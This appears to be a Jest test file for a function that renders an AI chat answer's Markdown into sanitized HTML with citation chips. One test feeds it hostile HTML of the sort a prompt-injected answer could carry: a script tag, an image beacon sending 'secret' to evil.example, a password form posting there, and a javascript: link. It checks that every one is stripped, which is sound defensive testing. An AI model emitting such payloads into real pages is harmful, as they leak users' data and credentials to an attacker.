import { renderAnswer, sourceLabel } from './answer-markdown';
import { aCitation } from './chat.testing';

/** Renders into a div, to read the result as HTML. */
function render(text: string, citations = [aCitation()]): HTMLDivElement {
  const div = document.createElement('div');
  div.append(renderAnswer(text, citations));
  return div;
}

const chips = (div: HTMLElement) =>
  [...div.querySelectorAll<HTMLButtonElement>('button[data-cite]')].map((b) => b.dataset['cite']);

describe('renderAnswer', () => {
  it('renders Markdown: emphasis, lists and tables', () => {
    const div = render(
      'Revenue **rose**.\n\n- 2024\n- 2023\n\n| Year | NOI |\n|---|---|\n| 2024 | $41.2m |',
    );

    expect(div.querySelector('strong')?.textContent).toBe('rose');
    expect(div.querySelectorAll('li')).toHaveLength(2);
    expect(div.querySelector('td')?.textContent).toBe('2024');
  });

  it('removes what a prompt-injected answer could misuse', () => {
    const div = render(
      'Hi <script>alert(1)</script><img src="https://evil.example/?d=secret" onerror="alert(2)">' +
        '<form action="https://evil.example"><input name="password"></form>' +
        '<a href="javascript:alert(3)">click</a> ![x](https://evil.example/pixel.png)',
    );

    expect(div.querySelector('script, img, form, input, [onerror]')).toBeNull();
    expect(div.querySelector('a')?.hasAttribute('href')).toBe(false);
    expect(div.innerHTML).not.toContain('evil.example');
  });

  it('opens https links in a new tab, without access to this page', () => {
    const link = render('See [the report](https://example.com/report).').querySelector('a')!;

    expect(link.getAttribute('href')).toBe('https://example.com/report');
    expect(link.target).toBe('_blank');
    expect(link.rel).toBe('noopener noreferrer');
    expect(render('[plain](http://example.com)').querySelector('a')?.hasAttribute('href')).toBe(
      false,
    );
  });

  it('turns each known [n] into a chip that says where it points', () => {
    const div = render('Revenue rose [1], and so did rent [1, 2].', [
      aCitation({ n: 1 }),
      aCitation({ n: 2, fileName: 'leases.pdf', page: 9, snippet: 'Rent rose 3%.' }),
    ]);

    expect(chips(div)).toEqual(['1', '1', '2']);
    expect(div.textContent?.trim()).toBe('Revenue rose 1, and so did rent 12.');
    const second = div.querySelectorAll('button')[2];
    expect(second.getAttribute('aria-label')).toBe('Source 2: leases.pdf, page 9');
    expect(second.title).toBe('leases.pdf, page 9\nRent rose 3%.');
    expect(second.type).toBe('button');
  });

  it('keeps a marker as text until its source is known, and in code', () => {
    const div = render('Rose [1] and [7].\n\n`list[1]`');

    expect(chips(div)).toEqual(['1']);
    expect(div.textContent).toContain('and [7].');
    expect(div.querySelector('code')?.textContent).toBe('list[1]');
  });
});

describe('sourceLabel', () => {
  it('names the file and page, or says the source was removed', () => {
    expect(sourceLabel(aCitation())).toBe('report.pdf, page 4');
    expect(sourceLabel(aCitation({ documentId: null, fileName: null }))).toBe('Source removed');
  });
});
